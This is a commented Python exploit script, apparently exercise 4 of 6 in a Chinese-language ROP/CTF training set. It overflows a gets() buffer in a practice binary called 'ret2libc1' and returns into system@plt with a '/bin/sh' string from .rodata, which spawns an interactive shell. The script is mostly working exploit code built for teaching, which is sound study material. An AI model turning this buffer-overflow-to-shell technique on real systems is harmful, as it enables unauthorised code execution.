#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp_ret2libc1.py —— 第 4 题：ret2plt(system) + rodata 里的 "/bin/sh"

栈布局（cdecl，参数在栈上）：
    [ pad ][ saved ebp ][ system@plt ][ 占位返回地址 ][ &"/bin/sh" ]
                                      ^system 的 ret^system 的参数 [esp+4]

system() 并不知道自己是被 call 进来的还是被 ret 进来的，
它只会按 cdecl 约定去读 [esp] 当返回地址、[esp+4] 当第一个参数。
"""
import sys
from common_rop import *

banner("[4/6] ret2libc1 —— system@plt + .rodata 中的 /bin/sh")

BIN = target("ret2libc1")
elf = ELF(BIN, checksec=False)

print(f"[*] 目标二进制 : {BIN}")
print(f"[*] 保护情况   : {elf.checksec()}")
print(f"[*] PIE         : {elf.pie}")

system_plt = elf.plt["system"]
binsh = elf.symbols["binsh"]     # 用符号地址：字符串搜索会先撞上提示语里的子串
off = pad(elf, "vuln", "gets")

print(f"[*] system@plt  = {hx(system_plt)}")
print(f"[*] /bin/sh     = {hx(binsh)}")
print(f"[*] main 里 secure() 的参数不是 /bin/sh，所以不能用 ret2text 那招")
print(f"[*] ebp - s     = {hx(off)}，填充 {off + 4} 字节")

payload = b"A" * (off + 4)
payload += p32(system_plt)
payload += p32(0xDEADBEEF)     # 占位：system 的"返回地址"，shell 退出后才会用到
payload += p32(binsh)          # system 的第一个参数

print(f"[*] payload 长度 = {len(payload)}")

io = process(BIN)
print(io.recvline().decode(errors="replace").strip())
deliver(io, payload)
interactive_or_exit(io, sys.argv)
